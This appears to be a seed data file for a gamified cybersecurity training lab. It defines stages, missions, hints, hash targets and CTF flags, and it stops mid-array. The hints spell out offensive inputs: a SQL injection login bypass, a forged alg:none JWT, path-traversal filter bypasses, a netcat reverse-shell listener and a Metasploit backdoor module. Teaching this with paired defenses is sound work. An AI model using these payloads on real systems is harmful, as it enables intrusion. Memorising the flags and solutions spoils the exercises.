import { computeMd5, computeSha256 } from './engine/crypto.ts';

export const HASH_STAGE3_MD5 = computeMd5('northstar');
export const HASH_STAGE3_RULE = computeMd5('Northstar2026');
export const HASH_STAGE3_SHA256 = computeSha256('cyber2026');
export const FLAG_STAGE1 = 'CF{L1NUX_P3RM_0WNR}';
export const FLAG_STAGE2 = 'CF{R3C0N_SYN_M4P}';
export const FLAG_STAGE3_XOR = 'CF{X0R_ECB_L34K}';
export const FLAG_STAGE4_JWT = 'CF{JWT_N0N3_F0RG3D}';
export const FLAG_STAGE5_SQLI = 'CF{SQLI_UN10N_M4ST3R_2026}';
export const FLAG_STAGE6_LFI = 'CF{LF1_D0T_BYP4SS}';
export const FLAG_STAGE7_SHELL = 'CF{R3V_SH3LL_C4TCH}';
export const FLAG_STAGE8_ROOT = 'CF{SUID_CR0N_R00T}';
export const FLAG_STAGE9_CLOUD = 'CF{1MDS_V1_L34K}';

export const STAGES_SEED = [
  {
    stage_number: 1,
    title: 'Linux Fundamentals',
    tool_name: 'ls / cd / cat / grep / find / chmod',
    category: 'Foundations',
    defensive_summary: 'Lock down world-writable files (0777) and protect dotfiles containing credentials using least-privilege octal permissions (600/640).',
    extra_tools: 'ss, ps, ssh',
  },
  {
    stage_number: 2,
    title: 'Network Recon',
    tool_name: 'nmap / nbtscan',
    category: 'Reconnaissance',
    defensive_summary: 'Close or filter unnecessary exposed services (Telnet, FTP, SMB, legacy NetBIOS) and rate-limit aggressive scan sweeps.',
    extra_tools: 'whois, dig, enum4linux, nessus-sim',
  },
  {
    stage_number: 3,
    title: 'Crypto & Passwords',
    tool_name: 'crypto / hashcat-sim',
    category: 'Cryptography',
    defensive_summary: 'Replace fast unsalted digests (MD5/SHA-256) and ECB encryption with Argon2id/bcrypt/scrypt and authenticated CBC/GCM modes.',
    extra_tools: 'john, aircrack-sim',
  },
  {
    stage_number: 4,
    title: 'Web Inspection & Auth',
    tool_name: 'curl / burp-sim',
    category: 'Web Security',
    defensive_summary: 'Reject unsigned JWT alg:none tokens, enforce strong signing secrets, set CSP/HttpOnly cookies, and output-encode untrusted HTML.',
    extra_tools: 'zap-sim, hydra-sim',
  },
  {
    stage_number: 5,
    title: 'SQL Injection Lab',
    tool_name: 'sqli-console / sqlmap-sim',
    category: 'Web Security',
    defensive_summary: 'Eliminate string-concatenated SQL by rewriting queries with parameterized prepared statements and least-privilege DB roles.',
    extra_tools: 'Isolated read-only SQLite sandbox',
  },
  {
    stage_number: 6,
    title: 'Fuzzing & Path Traversal',
    tool_name: 'ffuf-sim / lfi-probe',
    category: 'Web Security',
    defensive_summary: 'Canonicalize resolved filesystem paths (path.resolve / realpath) and enforce explicit base-directory allowlists.',
    extra_tools: 'gobuster-sim, nikto-sim',
  },
  {
    stage_number: 7,
    title: 'Exploitation & Shells',
    tool_name: 'msfconsole-sim / nc',
    category: 'Exploitation',
    defensive_summary: 'Patch vulnerable service banners and deploy egress firewall rules blocking outbound reverse-shell ports.',
    extra_tools: 'Staged vs stageless payloads',
  },
  {
    stage_number: 8,
    title: 'Linux Privilege Escalation',
    tool_name: 'linpeas-sim / sudo',
    category: 'Post-Exploitation',
    defensive_summary: 'Remove wildcard NOPASSWD sudo rules, fix writable root cron jobs, and rotate credentials exposed in .env and history.',
    extra_tools: 'bloodhound-sim',
  },
  {
    stage_number: 9,
    title: 'Cloud Security Audit',
    tool_name: 'aws-sim',
    category: 'Cloud',
    defensive_summary: 'Block public S3 access, scope IAM policies to least privilege, and mandate IMDSv2 session tokens.',
    extra_tools: 'prowler-sim, trivy-sim',
  },
  {
    stage_number: 10,
    title: 'Packet Analysis & IDS',
    tool_name: 'tcpdump-sim / suricata',
    category: 'Blue Team',
    defensive_summary: 'Author precise Suricata/Snort signatures that detect attack traffic while producing zero false positives on benign flows.',
    extra_tools: 'wireshark-sim, zeek-sim, snort-sim',
  },
  {
    stage_number: 11,
    title: 'SIEM Hunting & ATT&CK',
    tool_name: 'siem / mitre',
    category: 'Blue Team',
    defensive_summary: 'Correlate spikes across logs using KQL/SPL and reconstruct an accurate MITRE ATT&CK incident timeline.',
    extra_tools: 'splunk-sim',
  },
  {
    stage_number: 12,
    title: 'Malware Triage & Forensics',
    tool_name: 'triage / virustotal-sim / oledump-sim',
    category: 'Incident Response',
    defensive_summary: 'Inspect inert sample strings, macros, and IOCs safely, then isolate hosts, block C2 traffic, and rotate credentials.',
    extra_tools: 'yara-sim, volatility-sim, ghidra-sim, autopsy-sim',
  },
];

export const MISSIONS_SEED = [
  // Stage 1: Linux
  { stage: 1, order: 1, type: 'Drill 1', title: 'Reveal Hidden Dotfiles', briefing: 'List all files including hidden dotfiles in /home/operator to discover the hidden briefing note.', check_type: 'flag', check_target: 'dotfile_listed', xp: 40, credits: 30, h1: 'Standard ls hides filenames starting with a dot.', h2: 'Try adding the flag that lists all entries.', h3: 'Run: ls -la' },
  { stage: 1, order: 2, type: 'Drill 2', title: 'Extract the Note Flag', briefing: 'Read .hidden_note (or search with grep) to extract the Stage 1 token.', check_type: 'flag', check_target: 'read_hidden_note', xp: 50, credits: 40, h1: 'Use cat to print file contents.', h2: 'Target the dotfile you spotted in /home/operator.', h3: 'Run: cat .hidden_note' },
  { stage: 1, order: 3, type: 'Drill 3', title: 'Find World-Writable Files', briefing: 'Use find with -perm 0777 to locate the dangerously exposed secrets file in the virtual filesystem.', check_type: 'flag', check_target: 'found_0777', xp: 60, credits: 45, h1: 'find searches by name or permission bits.', h2: 'Pass -perm 0777 starting from /.', h3: 'Run: find / -perm 0777' },
  { stage: 1, order: 4, type: 'Boss Lab', title: 'Pipeline Search', briefing: 'Chain commands with a pipe (|) to grep for "CF{" inside /var/log/boot_audit.log and capture the operator token.', check_type: 'flag', check_target: 'stage1_pipe_grep', xp: 80, credits: 60, h1: 'Pipes pass the output of one command into the next.', h2: 'Read /var/log/boot_audit.log and pipe into grep.', h3: 'Run: cat /var/log/boot_audit.log | grep CF{' },
  { stage: 1, order: 5, type: 'Blue-Team', title: 'Tighten File Permissions', briefing: 'Harden /home/operator/secrets.env from 0777 to owner-only read/write (600).', check_type: 'defense', check_target: 'chmod_secrets_600', xp: 100, credits: 80, h1: '600 means rw------- (owner only).', h2: 'Use chmod with octal mode on /home/operator/secrets.env.', h3: 'Run: chmod 600 /home/operator/secrets.env' },

  // Stage 2: Recon
  { stage: 2, order: 1, type: 'Drill 1', title: 'Discover Live Hosts', briefing: 'Sweep the 10.13.37.0/24 lab subnet using a ping/host discovery scan.', check_type: 'flag', check_target: 'nmap_sn', xp: 50, credits: 40, h1: 'Use nmap host discovery flag without port scanning.', h2: 'Target the /24 subnet 10.13.37.0/24.', h3: 'Run: nmap -sn 10.13.37.0/24' },
  { stage: 2, order: 2, type: 'Drill 2', title: 'Service & Version Probe', briefing: 'Run a service version scan (-sV) on 10.13.37.20 to reveal exposed banners.', check_type: 'flag', check_target: 'nmap_sv_20', xp: 60, credits: 45, h1: 'Combine nmap with -sV to read version strings.', h2: 'Use -T2 if you want to keep trace low.', h3: 'Run: nmap -T2 -sV 10.13.37.20' },
  { stage: 2, order: 3, type: 'Drill 3', title: 'NetBIOS Name Sweep', briefing: 'Enumerate legacy NetBIOS names on the subnet with nbtscan.', check_type: 'flag', check_target: 'nbtscan_done', xp: 60, credits: 45, h1: 'nbtscan maps UDP 137 NetBIOS workgroups.', h2: 'Scan the 10.13.37.0/24 range.', h3: 'Run: nbtscan 10.13.37.0/24' },
  { stage: 2, order: 4, type: 'Boss Lab', title: 'Vulnerability Script Scan', briefing: 'Identify vulnerable services on 10.13.37.20 with nmap --script=vuln.', check_type: 'flag', check_target: 'nmap_vuln_20', xp: 90, credits: 70, h1: 'NSE vuln checks highlight known outdated banners.', h2: 'Pass --script=vuln with -sV targeting 10.13.37.20.', h3: 'Run: nmap -sV --script=vuln 10.13.37.20' },
  { stage: 2, order: 5, type: 'Blue-Team', title: 'Close Exposed Telnet/FTP', briefing: 'Patch or firewall port 21 (FTP) or 23 (Telnet) on 10.13.37.20 to reduce attack surface.', check_type: 'defense', check_target: 'patch_stage2_port', xp: 110, credits: 90, h1: 'Use patch port or firewall deny.', h2: 'Target 10.13.37.20 port 23 or 21.', h3: 'Run: firewall deny 10.13.37.20 23' },

  // Stage 3: Crypto & Passwords
  { stage: 3, order: 1, type: 'Drill 1', title: 'Decode Base64 Payload', briefing: 'Decode the intercepted Base64 token: Q0Z7QjY0X04wVF8zTkNSWVBUfQ==', check_type: 'flag', check_target: 'crypto_b64', xp: 50, credits: 40, h1: 'Base64 is encoding, not encryption.', h2: 'Use crypto b64dec followed by the token.', h3: 'Run: crypto b64dec Q0Z7QjY0X04wVF8zTkNSWVBUfQ==' },
  { stage: 3, order: 2, type: 'Drill 2', title: 'Spot ECB Pattern Leakage', briefing: 'Run the ECB vs CBC block comparison demo to see why identical plaintext blocks leak structure in ECB mode.', check_type: 'flag', check_target: 'crypto_ecb_demo', xp: 60, credits: 45, h1: 'crypto includes a built-in block mode visualizer.', h2: 'Try crypto ecb-vs-cbc.', h3: 'Run: crypto ecb-vs-cbc' },
  { stage: 3, order: 3, type: 'Drill 3', title: 'Crack Unsalted MD5', briefing: `Crack the leaked MD5 digest ${HASH_STAGE3_MD5} using rockyou_mini.txt.`, check_type: 'flag', check_target: 'crack_md5_basic', xp: 70, credits: 55, h1: 'hashcat-sim mode 0 is MD5.', h2: 'Pass -m 0 and the hash string.', h3: `Run: hashcat-sim -m 0 ${HASH_STAGE3_MD5}` },
  { stage: 3, order: 4, type: 'Boss Lab', title: 'Rule-Based Password Audit', briefing: `Crack the mutated MD5 hash ${HASH_STAGE3_RULE} by enabling mutation rules (-r).`, check_type: 'flag', check_target: 'crack_md5_rule', xp: 100, credits: 75, h1: 'Capitalization and trailing years bypass plain wordlists.', h2: 'Add -r to hashcat-sim -m 0.', h3: `Run: hashcat-sim -m 0 -r ${HASH_STAGE3_RULE}` },
  { stage: 3, order: 5, type: 'Blue-Team', title: 'Choose Slow Salted Hashing', briefing: 'Select a modern password hashing algorithm (argon2id, bcrypt, or scrypt) using: submit hash <algo>', check_type: 'defense', check_target: 'submit_slow_hash', xp: 110, credits: 90, h1: 'Fast digests like MD5/SHA-256 are unsafe for passwords.', h2: 'Memory-hard or adaptive slow KDFs resist cracking.', h3: 'Run: submit hash argon2id' },

  // Stage 4: Web & Auth
  { stage: 4, order: 1, type: 'Drill 1', title: 'Inspect HTTP Security Headers', briefing: 'Fetch response headers from http://10.13.37.30/ using curl -i to identify missing hardening headers.', check_type: 'flag', check_target: 'curl_headers', xp: 55, credits: 45, h1: 'curl -i displays both HTTP status/headers and body.', h2: 'Target http://10.13.37.30/.', h3: 'Run: curl -i http://10.13.37.30/' },
  { stage: 4, order: 2, type: 'Drill 2', title: 'Spot JWT alg:none Flaw', briefing: 'Inspect this forged token with burp-sim jwt: eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VyIjoiZ3Vlc3QiLCJyb2xlIjoiYWRtaW4ifQ.', check_type: 'flag', check_target: 'jwt_none_found', xp: 70, credits: 55, h1: 'An unsigned JWT ends with a trailing dot and alg:none.', h2: 'Use burp-sim jwt <token>.', h3: 'Run: burp-sim jwt eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VyIjoiZ3Vlc3QiLCJyb2xlIjoiYWRtaW4ifQ.' },
  { stage: 4, order: 3, type: 'Drill 3', title: 'Run Endpoint Intruder', briefing: 'Probe the API routes on the mock portal using burp-sim intruder /api/v1.', check_type: 'flag', check_target: 'burp_intruder_done', xp: 70, credits: 55, h1: 'burp-sim includes a lightweight intruder simulation.', h2: 'Target /api/v1.', h3: 'Run: burp-sim intruder /api/v1' },
  { stage: 4, order: 4, type: 'Boss Lab', title: 'Test XSS in Sandboxed Iframe', briefing: 'Open Inspector -> HTTP & XSS Lab and execute a safe XSS payload inside the isolated sandboxed iframe (no allow-same-origin).', check_type: 'flag', check_target: 'xss_sandbox_tested', xp: 100, credits: 80, h1: 'Use burp-sim repeater or click the Inspector tab.', h2: 'Submit a payload containing <script> or onerror= in the XSS tester.', h3: 'Click Run Payload in Inspector -> XSS Sandbox.' },
  { stage: 4, order: 5, type: 'Blue-Team', title: 'Harden Token & Output Defense', briefing: 'Submit the defensive web fix command: patch web-auth', check_type: 'defense', check_target: 'patch_web_auth', xp: 120, credits: 95, h1: 'Verify JWT signing algorithm allowlist and HTML output encoding.', h2: 'Run the patch command for web-auth.', h3: 'Run: patch web-auth' },

  // Stage 5: SQL Injection
  { stage: 5, order: 1, type: 'Drill 1', title: 'Auth Bypass in Login Form', briefing: 'Bypass the simulated portal login query using sqli-console --login or the SQLi Portal tab.', check_type: 'flag', check_target: 'sqli_auth_bypass', xp: 70, credits: 55, h1: 'SQL comments (--) truncate the password check.', h2: "Try username: admin' OR '1'='1' --", h3: `Run: sqli-console --login "admin' OR '1'='1' --" "x"` },
  { stage: 5, order: 2, type: 'Drill 2', title: 'Enumerate Isolated Tables', briefing: 'Use sqlmap-sim to enumerate tables inside the physically isolated SQLi sandbox database.', check_type: 'flag', check_target: 'sqlmap_tables', xp: 75, credits: 60, h1: 'Pass --tables to sqlmap-sim.', h2: 'Target http://10.13.37.30/users?id=1.', h3: 'Run: sqlmap-sim -u "http://10.13.37.30/users?id=1" --tables' },
  { stage: 5, order: 3, type: 'Drill 3', title: 'Dump Sandbox Users', briefing: 'Extract rows from sandbox_vuln_app_users using sqlmap-sim --dump or a real SELECT query.', check_type: 'flag', check_target: 'sqli_dump_users', xp: 85, credits: 65, h1: 'You can use real SQL in sqli-console or sqlmap-sim -T ... --dump.', h2: 'Target sandbox_vuln_app_users.', h3: 'Run: sqli-console "SELECT id, username, role, secret_note FROM sandbox_vuln_app_users"' },
  { stage: 5, order: 4, type: 'Boss Lab', title: 'Boolean-Blind / UNION Extract', briefing: 'Run a UNION SELECT query pulling secret_note from sandbox_vuln_app_users in the isolated DB.', check_type: 'flag', check_target: 'sqli_union_secret', xp: 110, credits: 85, h1: 'Match column count with UNION SELECT across sandbox_products and sandbox_vuln_app_users.', h2: 'Query sandbox_products UNION SELECT id, username, role, secret_note, 0 FROM sandbox_vuln_app_users.', h3: 'Run: sqli-console "SELECT id, sku, name, category FROM sandbox_products UNION SELECT id, username, role, secret_note FROM sandbox_vuln_app_users"' },
  { stage: 5, order: 5, type: 'Blue-Team', title: 'Rewrite With Parameters', briefing: 'Submit a safe parameterized SELECT query using: submit sqli-fix <query> (or via the SQLi Portal tab).', check_type: 'defense', check_target: 'sqli_param_fix', xp: 125, credits: 100, h1: 'Use ? or $1 instead of string concatenation.', h2: 'Example: SELECT id, username FROM sandbox_vuln_app_users WHERE username = ?', h3: 'Run: submit sqli-fix "SELECT id, username FROM users WHERE username = ?"' },

  // Stage 6: Fuzzing & LFI
  { stage: 6, order: 1, type: 'Drill 1', title: 'Fuzz Hidden Web Routes', briefing: 'Use ffuf-sim to discover hidden endpoints on http://10.13.37.40/FUZZ.', check_type: 'flag', check_target: 'ffuf_done', xp: 65, credits: 50, h1: 'FUZZ marks where wordlist entries are substituted.', h2: 'Run ffuf-sim with -u http://10.13.37.40/FUZZ.', h3: 'Run: ffuf-sim -u http://10.13.37.40/FUZZ' },
  { stage: 6, order: 2, type: 'Drill 2', title: 'Basic Path Traversal Probe', briefing: 'Trigger simulated traversal detection against /etc/passwd with lfi-probe.', check_type: 'flag', check_target: 'lfi_basic', xp: 75, credits: 60, h1: 'Use ../ segments to walk up directories.', h2: 'Try --path ../../etc/passwd.', h3: 'Run: lfi-probe --path ../../etc/passwd' },
  { stage: 6, order: 3, type: 'Drill 3', title: 'Bypass Naive ../ Filter', briefing: 'Use doubled traversal (....//) to bypass a naive non-recursive strip filter.', check_type: 'flag', check_target: 'lfi_bypass', xp: 85, credits: 65, h1: 'Stripping "../" once turns "....//" into "../".', h2: 'Pass ....//....//etc/passwd to lfi-probe.', h3: 'Run: lfi-probe --path ....//....//etc/passwd' },
  { stage: 6, order: 4, type: 'Boss Lab', title: 'Inspect Log Poisoning Vector', briefing: 'Probe /var/log/access.log via lfi-probe to observe how unescaped User-Agent entries become executable context.', check_type: 'flag', check_target: 'lfi_log_poison', xp: 110, credits: 85, h1: 'Target /var/log/access.log via traversal.', h2: 'Use ....//....//var/log/access.log.', h3: 'Run: lfi-probe --path ....//....//var/log/access.log' },
  { stage: 6, order: 5, type: 'Blue-Team', title: 'Canonicalize & Allowlist Paths', briefing: 'Submit an LFI remediation snippet containing both path resolution and an allowlist/boundary check.', check_type: 'defense', check_target: 'lfi_fix', xp: 125, credits: 100, h1: 'Use path.resolve plus startsWith(baseDir) or an allowlist.', h2: 'Pass your fix to submit lfi-fix "...".', h3: 'Run: submit lfi-fix "const safe = path.resolve(base, name); if (!safe.startsWith(allowlist)) throw Error()"' },

  // Stage 7: Exploitation & Shells
  { stage: 7, order: 1, type: 'Drill 1', title: 'Search Exploit Modules', briefing: 'Search the simulated framework for vsftpd modules.', check_type: 'flag', check_target: 'msf_search', xp: 65, credits: 50, h1: 'Use msfconsole-sim search <keyword>.', h2: 'Search for vsftpd.', h3: 'Run: msfconsole-sim search vsftpd' },
  { stage: 7, order: 2, type: 'Drill 2', title: 'Configure Target Options', briefing: 'Load exploit/unix/ftp/vsftpd_234_backdoor and set RHOSTS to 10.13.37.50.', check_type: 'flag', check_target: 'msf_configured', xp: 75, credits: 60, h1: 'Use "use <module>" then "set RHOSTS 10.13.37.50".', h2: 'Both steps update your simulated session state.', h3: 'Run: msfconsole-sim use exploit/unix/ftp/vsftpd_234_backdoor && msfconsole-sim set RHOSTS 10.13.37.50' },
  { stage: 7, order: 3, type: 'Drill 3', title: 'Start Netcat Reverse Listener', briefing: 'Open a simulated netcat listener on port 4444 to catch reverse shells.', check_type: 'flag', check_target: 'nc_listener', xp: 75, credits: 60, h1: 'Use -lvnp flags with nc.', h2: 'Listen on port 4444.', h3: 'Run: nc -lvnp 4444' },
  { stage: 7, order: 4, type: 'Boss Lab', title: 'Run Simulated Exploit', briefing: 'Execute the configured simulated exploit against 10.13.37.50.', check_type: 'flag', check_target: 'msf_exploited', xp: 120, credits: 90, h1: 'Make sure RHOSTS is set to 10.13.37.50 first.', h2: 'Run msfconsole-sim exploit.', h3: 'Run: msfconsole-sim exploit' },
  { stage: 7, order: 5, type: 'Blue-Team', title: 'Restrict Outbound Egress 4444', briefing: 'Add an egress firewall rule blocking outbound port 4444.', check_type: 'defense', check_target: 'egress_4444_blocked', xp: 130, credits: 105, h1: 'Reverse shells rely on unrestricted outbound ports.', h2: 'Use firewall deny egress <port>.', h3: 'Run: firewall deny egress 4444' },

  // Stage 8: Linux PrivEsc
  { stage: 8, order: 1, type: 'Drill 1', title: 'Audit Sudo Privileges', briefing: 'Check what commands the operator can run via sudo -l.', check_type: 'flag', check_target: 'sudo_l_done', xp: 70, credits: 55, h1: 'sudo -l lists permitted NOPASSWD or root commands.', h2: 'Run sudo -l.', h3: 'Run: sudo -l' },
  { stage: 8, order: 2, type: 'Drill 2', title: 'Locate SUID Binaries', briefing: 'Scan for misconfigured SUID binaries with linpeas-sim --suid.', check_type: 'flag', check_target: 'linpeas_suid', xp: 75, credits: 60, h1: 'SUID runs binaries with the owner privileges (often root).', h2: 'Use linpeas-sim with --suid.', h3: 'Run: linpeas-sim --suid' },
  { stage: 8, order: 3, type: 'Drill 3', title: 'Inspect Writable Cron Jobs', briefing: 'Audit scheduled tasks for writable root scripts with linpeas-sim --cron.', check_type: 'flag', check_target: 'linpeas_cron', xp: 80, credits: 65, h1: 'A root cron running a user-writable script grants instant root.', h2: 'Run linpeas-sim --cron.', h3: 'Run: linpeas-sim --cron' },
  { stage: 8, order: 4, type: 'Boss Lab', title: 'Discover Leaked .env Secrets', briefing: 'Run linpeas-sim --all (or --secrets) to uncover plaintext secrets in .env and bash history.', check_type: 'flag', check_target: 'linpeas_secrets', xp: 115, credits: 90, h1: 'Secrets left in history files often grant lateral root access.', h2: 'Run linpeas-sim --secrets or --all.', h3: 'Run: linpeas-sim --all' },
  { stage: 8, order: 5, type: 'Blue-Team', title: 'Harden Sudoers & Cron', briefing: 'Apply Stage 8 hardening to sudoers, cron, and secrets using patch sudo.', check_type: 'defense', check_target: 'patch_sudo', xp: 135, credits: 110, h1: 'Remove NOPASSWD interpreters and root-own cron scripts.', h2: 'Use patch sudo.', h3: 'Run: patch sudo' },

  // Stage 9: Cloud
  { stage: 9, order: 1, type: 'Drill 1', title: 'Enumerate S3 Buckets', briefing: 'List simulated cloud storage buckets with aws-sim s3 ls.', check_type: 'flag', check_target: 'aws_s3_ls', xp: 70, credits: 55, h1: 'Look for buckets marked PUBLIC.', h2: 'Run aws-sim s3 ls.', h3: 'Run: aws-sim s3 ls' },
  { stage: 9, order: 2, type: 'Drill 2', title: 'Read Public Backup Object', briefing: 'Read the exposed object inside northstar-backups-public.', check_type: 'flag', check_target: 'aws_s3_read', xp: 80, credits: 60, h1: 'Use aws-sim s3 read <bucket>/<object>.', h2: 'Object key: deploy-notes.txt.', h3: 'Run: aws-sim s3 read northstar-backups-public/deploy-notes.txt' },
  { stage: 9, order: 3, type: 'Drill 3', title: 'Review Overbroad IAM Policies', briefing: 'Audit simulated IAM policies for wildcard (*) admin permissions.', check_type: 'flag', check_target: 'aws_iam_list', xp: 85, credits: 65, h1: 'Use aws-sim iam list.', h2: 'Spot policies granting Action: * on Resource: *.', h3: 'Run: aws-sim iam list' },
  { stage: 9, order: 4, type: 'Boss Lab', title: 'Metadata Credential Leakage', briefing: 'Query the simulated 169.254.169.254 IMDSv1 endpoint text to see how SSRF leaks IAM role keys.', check_type: 'flag', check_target: 'aws_imds_v1', xp: 120, credits: 95, h1: '169.254.169.254 is strictly simulated text inside CyberForge.', h2: 'Run aws-sim imds.', h3: 'Run: aws-sim imds' },
  { stage: 9, order: 5, type: 'Blue-Team', title: 'Enforce IMDSv2 & Block Public S3', briefing: 'Remediate IMDSv1 by enforcing IMDSv2 session tokens with patch imds.', check_type: 'defense', check_target: 'patch_imds', xp: 140, credits: 115, h1: 'IMDSv2 requires a PUT token request header that simple SSRF GETs lack.', h2: 'Also remediate the public bucket with patch cloud northstar-backups-public.', h3: 'Run: patch imds' },

  // Stage 10: Packet Analysis & IDS
  { stage: 10, order: 1, type: 'Drill 1', title: 'Inspect Replayed Packets', briefing: 'View the replayed packet capture containing Stage 2, 5, and 7 traffic.', check_type: 'flag', check_target: 'tcpdump_all', xp: 70, credits: 55, h1: 'Use tcpdump-sim to review packets.', h2: 'Try --filter all or --filter sqli.', h3: 'Run: tcpdump-sim --filter all' },
  { stage: 10, order: 2, type: 'Drill 2', title: 'Isolate SQLi Traffic Payloads', briefing: 'Filter the capture for SQL injection payloads using tcpdump-sim --filter sqli.', check_type: 'flag', check_target: 'tcpdump_sqli', xp: 80, credits: 60, h1: 'Notice common payload tokens across attack requests.', h2: 'Compare against benign HTTP requests so your rule avoids false positives.', h3: 'Run: tcpdump-sim --filter sqli' },
  { stage: 10, order: 3, type: 'Drill 3', title: 'Inspect Reverse-Shell Handshake', briefing: 'Filter the capture for shell traffic using tcpdump-sim --filter shell.', check_type: 'flag', check_target: 'tcpdump_shell', xp: 80, credits: 60, h1: 'Reverse shells often target high ports like 4444.', h2: 'Run tcpdump-sim --filter shell.', h3: 'Run: tcpdump-sim --filter shell' },
  { stage: 10, order: 4, type: 'Boss Lab', title: 'Test Suricata Rule in Inspector', briefing: 'Author and run a valid Suricata rule catching attack traffic (TP >= 2) with zero false positives.', check_type: 'flag', check_target: 'suricata_tested', xp: 120, credits: 95, h1: 'Use suricata --test "<rule>" or open Inspector -> Rule Tester.', h2: 'Match UNION SELECT on http traffic.', h3: 'Run: suricata --test "alert http any any -> any any (msg:\\"SQLi\\"; content:\\"UNION SELECT\\"; sid:1000001;)"' },
  { stage: 10, order: 5, type: 'Blue-Team', title: 'Zero False-Positive Detection', briefing: 'Verify a rule that achieves TP >= 2 and FP = 0 against the replayed benign + attack corpus.', check_type: 'defense', check_target: 'suricata_clean_pass', xp: 145, credits: 120, h1: 'Specific content matches eliminate benign traffic alerts.', h2: 'Use Inspector -> Rule Tester or suricata --test.', h3: 'alert http any any -> any any (msg:"SQLi UNION"; content:"UNION SELECT"; sid:1000001;)' },

  // Stage 11: SIEM & MITRE
  { stage: 11, order: 1, type: 'Drill 1', title: 'Filter HIGH Severity Events', briefing: 'Query seeded server_logs using KQL: siem "SecurityEvent | where severity == HIGH".', check_type: 'flag', check_target: 'siem_high', xp: 75, credits: 60, h1: 'Use KQL pipe syntax with where.', h2: 'Filter severity == HIGH.', h3: 'Run: siem "SecurityEvent | where severity == HIGH"' },
  { stage: 11, order: 2, type: 'Drill 2', title: 'Aggregate by MITRE TTP', briefing: 'Group events by ATT&CK technique using summarize count() by mitre_ttp.', check_type: 'flag', check_target: 'siem_summarize', xp: 85, credits: 65, h1: 'Aggregations reveal noisy spike windows fast.', h2: 'Pipe into summarize count() by mitre_ttp.', h3: 'Run: siem "SecurityEvent | summarize count() by mitre_ttp"' },
  { stage: 11, order: 3, type: 'Drill 3', title: 'Review ATT&CK Technique', briefing: 'Look up T1046 or T1190 using the mitre command.', check_type: 'flag', check_target: 'mitre_lookup', xp: 75, credits: 60, h1: 'T1046 = Network Service Discovery, T1190 = Exploit Public-Facing App.', h2: 'Pass a technique ID to mitre.', h3: 'Run: mitre T1190' },
  { stage: 11, order: 4, type: 'Boss Lab', title: 'Isolate Attacker Source IP', briefing: 'Query logs for source_ip == 10.13.37.99 to reconstruct the full intrusion path.', check_type: 'flag', check_target: 'siem_attacker_ip', xp: 115, credits: 90, h1: 'Filter where source_ip == 10.13.37.99.', h2: 'Check the chronological order of TTPs.', h3: 'Run: siem "SecurityEvent | where source_ip == 10.13.37.99"' },
  { stage: 11, order: 5, type: 'Blue-Team', title: 'Submit Mapped Incident Timeline', briefing: 'Submit the ordered ATT&CK chain (recon -> web exploit -> shell -> privesc).', check_type: 'defense', check_target: 'mitre_timeline_done', xp: 150, credits: 125, h1: 'Include T1046, T1190, T1059, and T1068.', h2: 'Order them chronologically separated by commas.', h3: 'Run: mitre timeline T1046,T1190,T1059,T1068' },

  // Stage 12: Malware Triage
  { stage: 12, order: 1, type: 'Drill 1', title: 'List Inert Samples', briefing: 'Enumerate the seeded inert malware metadata samples with triage list.', check_type: 'flag', check_target: 'triage_list', xp: 75, credits: 60, h1: 'All samples are inert text records — never executable.', h2: 'Run triage list.', h3: 'Run: triage list' },
  { stage: 12, order: 2, type: 'Drill 2', title: 'Inspect Suspicious VBA Macro', briefing: 'Examine the mock Office macro stream inside sample 1 using oledump-sim 1.', check_type: 'flag', check_target: 'oledump_done', xp: 85, credits: 65, h1: 'AutoOpen triggers execution when a user enables macros.', h2: 'Run oledump-sim 1.', h3: 'Run: oledump-sim 1' },
  { stage: 12, order: 3, type: 'Drill 3', title: 'Reputation Hash Lookup', briefing: 'Query the seeded threat-intel report for sample 1 using virustotal-sim 1.', check_type: 'flag', check_target: 'vt_lookup', xp: 85, credits: 65, h1: 'virustotal-sim works offline against mock sample hashes.', h2: 'Pass 1 or the sample MD5/SHA-256.', h3: 'Run: virustotal-sim 1' },
  { stage: 12, order: 4, type: 'Boss Lab', title: 'Map Behavior Tree & IOCs', briefing: 'Inspect both behavior and IOCs for sample 1 with triage iocs 1 (or open Inspector -> Malware Triage).', check_type: 'flag', check_target: 'triage_iocs', xp: 125, credits: 100, h1: 'IOCs include C2 domain, beacon IP, and persistence key.', h2: 'Run triage iocs 1.', h3: 'Run: triage iocs 1' },
  { stage: 12, order: 5, type: 'Blue-Team', title: 'Contain & Recover Endpoint', briefing: 'Execute containment for sample 1 (isolate, block_c2, or reset_creds) to complete Zero-to-Root!', check_type: 'defense', check_target: 'sample_contained', xp: 200, credits: 150, h1: 'Use triage contain 1 isolate (or button in Inspector).', h2: 'Containment stops lateral spread before reimaging.', h3: 'Run: triage contain 1 isolate' },
];

export const BONUS_DRILLS_SEED = [
  { stage: 1, tool: 'ss', track: 'core', title: 'Check Listening Sockets', briefing: 'Run ss -tulpn to inspect open simulated listeners.', target: 'bonus_ss', xp: 35, credits: 25 },
  { stage: 1, tool: 'ps', track: 'core', title: 'Inspect Running Processes', briefing: 'Run ps aux to spot running daemons.', target: 'bonus_ps', xp: 35, credits: 25 },
  { stage: 1, tool: 'ssh', track: 'core', title: 'Key-Based Console Login', briefing: 'Run ssh -i ~/.ssh/lab_key operator@10.13.37.10.', target: 'bonus_ssh', xp: 40, credits: 30 },
  { stage: 2, tool: 'whois', track: 'core', title: 'WHOIS Domain Recon', briefing: 'Run whois northstar-corp.sim.', target: 'bonus_whois', xp: 35, credits: 25 },
  { stage: 2, tool: 'dig', track: 'core', title: 'DNS Record & AXFR Check', briefing: 'Run dig northstar-corp.sim TXT (or AXFR).', target: 'bonus_dig', xp: 40, credits: 30 },
  { stage: 2, tool: 'enum4linux', track: 'core', title: 'Enumerate SMB Shares', briefing: 'Run enum4linux -a 10.13.37.25.', target: 'bonus_enum4linux', xp: 45, credits: 35 },
  { stage: 2, tool: 'nessus-sim', track: 'core', title: 'Review CVSS Scan Report', briefing: 'Run nessus-sim --scan 10.13.37.20.', target: 'bonus_nessus', xp: 45, credits: 35 },
  { stage: 3, tool: 'john', track: 'core', title: 'Crack Multi-Line Hash File', briefing: 'Run john --format=md5 /home/operator/leaked.hashes.', target: 'bonus_john', xp: 50, credits: 40 },
  { stage: 3, tool: 'aircrack-sim', track: 'core', title: 'Audit WPA2 Capture', briefing: 'Run aircrack-sim -w rockyou_mini.txt corp_wifi.cap.', target: 'bonus_aircrack_sim', xp: 55, credits: 40 },
